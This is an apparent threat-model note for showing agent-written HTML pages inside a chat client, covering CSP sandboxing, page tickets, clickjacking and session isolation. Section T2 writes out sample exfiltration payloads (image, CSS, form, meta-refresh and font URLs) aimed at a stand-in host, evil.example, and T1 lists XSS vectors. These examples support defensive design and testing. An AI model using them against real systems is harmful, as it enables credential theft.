# Visual replies: threat model

A supervisor can attach an HTML page to a reply: a report with diagrams, screenshots or video. Commander shows the page inline, inside the conversation, and offers to open it in its own tab. Agent HTML is untrusted input. A model writes it, and a prompt injection can steer that model, so we assume the page is hostile.

This note covers the attack surface and the controls that hold the line. The normative Commander security rules live in the [security ADR](../../specs/2026-08-08-commander-security-architecture.md). This feature adds one route and one CSP directive to those rules and weakens nothing else.

## What the operator gets

1. The supervisor publishes a `.html` file with the `artifact` tool and attaches the artifact id to a reply with `coordination action=message attachment=<id>`. Both paths already exist.
2. Commander sees an attachment with `mime: text/html`. Below the file card it renders a frame, `<iframe sandbox="" referrerpolicy="no-referrer">`.
3. Commander asks the machine for a page ticket with a DPoP-authenticated `POST /v1/sessions/{session}/artifacts/{artifact}/page`. The machine answers with `/v1/pages/{ticket}/{artifact}`, and that URL becomes the frame's `src`.
4. Tapping the file card opens the same ticket URL in a new tab, never the raw blob URL. Both views get the same response headers.

The page can reference sibling artifacts by id, for example `<img src="art-1a2b3c4d">`. The URL is relative, so it resolves under the same ticket path. A sibling must also be attached to a reply in the same conversation. A page can also inline its images, SVG diagrams and fonts as `data:` URIs.

## Assets

| Asset | Where it lives | Who must never reach it |
| --- | --- | --- |
| DPoP device key (non-extractable) and opaque credential | Commander origin, IndexedDB | The page |
| Machine catalog and pairing state | Commander origin, IndexedDB and `localStorage` | The page |
| The operator's attention (clicks, keystrokes) | Commander's document | The page, apart from clicks inside its own frame |
| The operator's network identity (IP, read receipts) | Browser | Third-party hosts the page names |
| Other sessions' artifacts | Machine store | A ticket holder for a different session |

## Response headers on `/v1/pages/*`

The machine sets these headers on every page response, including its sub-assets. The response never passes through Commander's document.

```text
Content-Security-Policy: sandbox; default-src 'none'; img-src 'self' data:; media-src 'self' data:; style-src 'self' 'unsafe-inline'; font-src 'self' data:; base-uri 'none'; form-action 'none'; frame-ancestors <minting origin>
Content-Type: <the artifact's recorded type, never sniffed>
X-Content-Type-Options: nosniff
Referrer-Policy: no-referrer
Cache-Control: no-store
```

The route marks its response with a page policy that the machine's shared security-header layer serves in place of Commander's own. The machine's general `X-Frame-Options: DENY` is left off these responses only. An SVG sub-asset also keeps the media route's `default-src 'none'; sandbox` policy beside the page policy. `frame-ancestors` takes its place and names exactly one origin. The policy text lives in `cas-cli/src/hub/visual_page_csp.txt`. The Rust route and the browser journey's machine double both read that file, so they can't drift apart.

One response is not the stored file byte for byte. Safari gives a framed page the device's colour scheme, not Commander's, and a page without script can't be told otherwise. The frame's URL carries `?theme=light|dark`. For a whole-page request with that parameter, if the page is at most 4 MiB and its first 16 KiB declare both schemes, the route changes two things: it adds one inline `<style>` rule after the doctype, on screen only, that sets `color-scheme` on the root for `light-dark()`, and it rewrites each `@media` query in the page's own `<style>` elements that tests `prefers-color-scheme`, so that on screen it answers for that scheme and in print it stays exactly what the page wrote. Paper therefore keeps each page's own palette under either scheme. A query shape the route does not read (`or`, `not`, nesting) is left as written. Nothing added is script or an external reference, and the policy above already allows inline style. Ranged reads and sub-assets are never touched.

## Threats and controls

### T1: XSS, where the page runs script against Commander

*Attack.* `<script>`, `onerror=`, `javascript:` URLs, or SVG script try to read `document.cookie`, `localStorage` or IndexedDB, or to reach `parent.document`.

*Controls.*

- The CSP `sandbox` directive has no `allow-scripts`, so no script runs at all: inline, external, event handler or `javascript:` URL. The header applies in the frame and in a new tab alike, because it doesn't depend on Commander's `sandbox` attribute.
- `sandbox` without `allow-same-origin` gives the page an opaque origin. Even if script did run, it couldn't read the machine origin's storage, or Commander's storage when Commander is served from the machine. Commander stores no cookies by design.
- Commander adds a second, independent `sandbox=""` on the iframe. A misconfigured header still leaves the frame scriptless and opaque.
- Commander never parses, sanitizes or inserts the page markup. No agent HTML ever reaches Commander's document.

*Proof.* The journey loads a hostile page whose inline script, `onerror` handler and `javascript:` link would each leave a visible mark and try to post a message to Commander. The test asserts that no mark appears, no message arrives, and Commander's `localStorage` and IndexedDB are unchanged. A Rust test asserts the exact header on the page and on a sub-asset.

### T2: credential exfiltration, where the page sends data to another host

*Attack.* `<img src="https://evil.example/?k=…">`, CSS `background:url(https://evil…)`, `<link rel=prefetch>`, `<form action=https://evil…>`, `<meta http-equiv=refresh content="0;url=https://evil…">`, a font from a third-party host, or `<video src=https://evil…>`.

*Controls.*

- `default-src 'none'` covers everything that isn't named. `connect-src` falls back to `'none'`. Images, media, styles and fonts may only come from the machine origin (`'self'`) or `data:`. `form-action 'none'` blocks form posts, and the sandbox blocks form submission and automatic features as well.
- The page holds no secret worth exfiltrating. It's the agent's own content, and its opaque origin can't reach a DPoP key or credential.
- The ticket in the URL is a short-lived read capability. It is scoped to one session's artifacts on one machine and bound to one frame-ancestor origin. `Referrer-Policy: no-referrer` stops it from leaving in a `Referer` header, and `Cache-Control: no-store` keeps it out of shared caches.

*Proof.* The journey's hostile page names `https://evil.example` in an image, a stylesheet, a meta refresh, a form, a font and a video. The test records every request the browser makes and asserts that none of them targets `evil.example`.

*Residual.* A user who clicks a plain link inside the frame navigates that frame, and only that frame, to the link's target. In a page opened in its own tab, the same click navigates that tab. The navigation is a deliberate operator action, it is not automatic, and the target still can't reach Commander. Commander doesn't intercept the click.

### T3: clickjacking and top-window takeover

*Attack.* The page navigates `window.top` to a phishing copy of Commander, opens pop-ups, or draws a fake "Re-pair this machine" dialog over Commander. In the other direction, a third-party site frames a ticket URL, or frames Commander, to trick the operator into a click.

*Controls.*

- The sandbox omits `allow-top-navigation`, `allow-top-navigation-by-user-activation`, `allow-popups` and `allow-modals`. The page can't move `top`, open windows, or raise alerts.
- The frame is confined to its box in the thread. Its size is fixed by Commander's layout, `overflow` is clipped, and the page can't paint outside the frame.
- `frame-ancestors <minting origin>` means only the Commander origin that minted the ticket can embed the page. Any other site gets a blocked frame.
- Commander itself keeps `frame-ancestors 'none'` and `X-Frame-Options: DENY`. Its own CSP gains one directive, `frame-src 'self' https: http://127.0.0.1:*`, so that it can embed pages from a paired machine. The scheme allowance follows the same reasoning as `connect-src`: paired machines live on arbitrary hosts, and Commander only builds frame URLs from a paired machine's base URL and a ticket that machine issued.

*Proof.* The journey asserts that `top.location` and the window count are unchanged after the hostile page's top-navigation, `target=_top`, `target=_blank` and `window.open` attempts. A Rust test asserts `frame-ancestors` names exactly the minting origin and that Commander's CSP still carries `frame-ancestors 'none'`.

### T4: privilege confusion between sessions or machines

*Attack.* A page names another session's artifact id, or replays a ticket after the device is revoked.

*Controls.* The machine issues a ticket only after a DPoP `SessionRead` check on that exact session, and only for committed HTML attached to an operator reply in that session's thread. The ticket stores the session, the page artifact and the minting device's context. Every byte, page or sub-asset, goes through the shared session artifact path (`hub/artifact_proxy.rs`). That path rechecks the device's live permission on every fetch and serves only committed artifacts attached to that session's thread, within the 25 MiB cap, with Range support, and never forwards a Cloud bearer. A page is served only if it is `text/html`. A sub-asset is served only if it is `image/*`, `video/*`, `audio/*`, `font/*` or `text/css`. A ticket expires after 10 minutes and lives only in memory, so a machine restart drops it. Revoking the device closes its pages at the next fetch.

*Proof.* Rust tests cover the following. Minting without DPoP is refused. Minting for a non-HTML file, a missing file or another session's file gives 404. A second page, a sub-asset of a disallowed type, another session's file and an unknown ticket each give 404. A revoked device's page stops opening. A unit test covers expiry.

### T5: a theme's scene, where agent script runs behind Commander (cas-0625)

*Attack.* An agent-written scene runs script in a frame inside Commander's window. It tries to read or drive Commander, send data out, navigate the window away, or burn the CPU.

*Controls.* The scene is served from its own route, never from a visual-reply ticket (`hub/theme_routes.rs`, `scene_csp` in `hub/visual_pages.rs`). Its policy is the page policy with `default-src 'none'` plus `sandbox allow-scripts; script-src 'unsafe-inline'` and no `'self'`. So the document has an opaque origin (no storage, no cookies, no reach into Commander), has no `connect-src` (no fetch, XHR, socket, beacon, worker or child frame), loads only `data:` images and fonts, and cannot open popups or navigate the top window. `frame-ancestors` is the origin that minted the ticket. Commander sets `sandbox="allow-scripts"` on the frame too, so both ends hold the same line, and the frame is inert: `pointer-events: none`, `aria-hidden`, no tab stop. The scene must fit 100,000 bytes. The CPU is bounded by the heartbeat (`scene-layer.ts`): a scene silent for 3 s, over budget on 3 beats in a row, or that loads a second document is removed and the header says "scene paused". A hidden tab pauses it and is never judged.

*Proof.* `hub-web/e2e/scene-sandbox.spec.ts` serves a hostile scene under the exact policy and shows its fetch, XHR, WebSocket, worker, image, beacon, popup, top navigation, parent access, storage and cookie attempts all blocked and an unrelated host hearing nothing, with a control without the policy that does reach it. Rust tests pin the policy string and the ticket's scope and revocation (`hub/tests.rs`, `theme_scene_is_ticketed_and_served_in_a_script_only_sandbox`; `visual_pages.rs`). `scene-layer.test.ts` covers the silence, overrun, second-load, port closure and ignored-window-pong rails. The Commander journeys (HUB-J10, `dark-theme.journey.ts`) run a scene stuck in `while (true) {}`, a heavy one and one that navigates itself away: the conversation list stays clickable while the loop spins, and each scene is removed with the header saying "scene paused". A scene that navigates after accepting the hello loses its port: even when its destination holds a load open and posts window pongs, the watchdog removes it and no window feed reaches it. This probe does not establish document identity before the first hello. A probe in Chromium 159 (a sandboxed frame from the same site as the page, spinning) kept the page's timer on schedule (61 ticks of 60 expected in 3 s) and a click answered in 25 to 30 ms, which fits sandboxed frames running in their own process; other engines were not measured.

*Channel.* On the first load only, Commander transfers one `MessagePort` in a versioned `{scene:"hello",version:1}` window message. State, the single fixed v1 time-of-day bucket and watchdog ping/pong use that port. Commander installs no window-message listener for scenes. Only an exact `{scene:"pong",frames,work}` on the port affects watchdog accounting; other inbound messages have no effect. Scene fixtures accept the hello only from their parent and remove their window listener after accepting it. Commander closes its port when removing the frame. The only application signal reveals nothing the scene could not already read from Date; no operator activity feed is sent. Existing motion, viewport and colour-scheme controls remain as in slice 1.

*Residual.* CSP cannot stop a frame navigating itself to an `https:` host, because Commander's `frame-src` allows `https:`. Its sandbox attribute persists, preventing access to Commander, but the first load does not identify the stored scene document. A scene can navigate during parsing or its own load handler so the destination receives the initial port, answers the watchdog and remains framed. A token or nonce alone would not fix this: the scene could forward it in the navigation URL. Such a destination can make network requests, but the application signal it receives is only an ambient local time bucket available from Date. Navigation after port delivery loses the document-owned port; window pongs cannot preserve it, and three visible silent seconds or a completed second load remove the frame. Hidden time is not judged. A trusted hub-served wrapper that blocks scene navigation is required before any operator activity signals can be enabled; that work belongs to slice 4b. The hosted Commander origin needs the same `frame-src` amendment as visual replies.

## Limits, stated plainly

- No script in a visual reply, ever, in this version (a theme's scene is the one exception, T5). That means no interactive charts. A diagram reaches the page as SVG, either inline or as a sibling artifact. Allowing scripts would need a separate review covering self-navigation exfiltration and a dedicated origin.
- Agent-published video and audio files can't upload to Cloud yet, because the upload type list excludes them; a separate follow-up owns that change. For now a page carries video inline as a `data:` URI, within the 25 MiB artifact cap.
- The hosted Commander origin (`hub.petrastella.io`) sets its CSP outside this repository. It needs the same `frame-src` amendment before inline pages render there. Until then, a hosted Commander still opens the page in a tab.
- The machine fetches pages server-side from the committed Cloud copy, through the same session artifact path that inline media uses. A page that never reached Cloud can't render, and the card says why, exactly as it does for any other file.
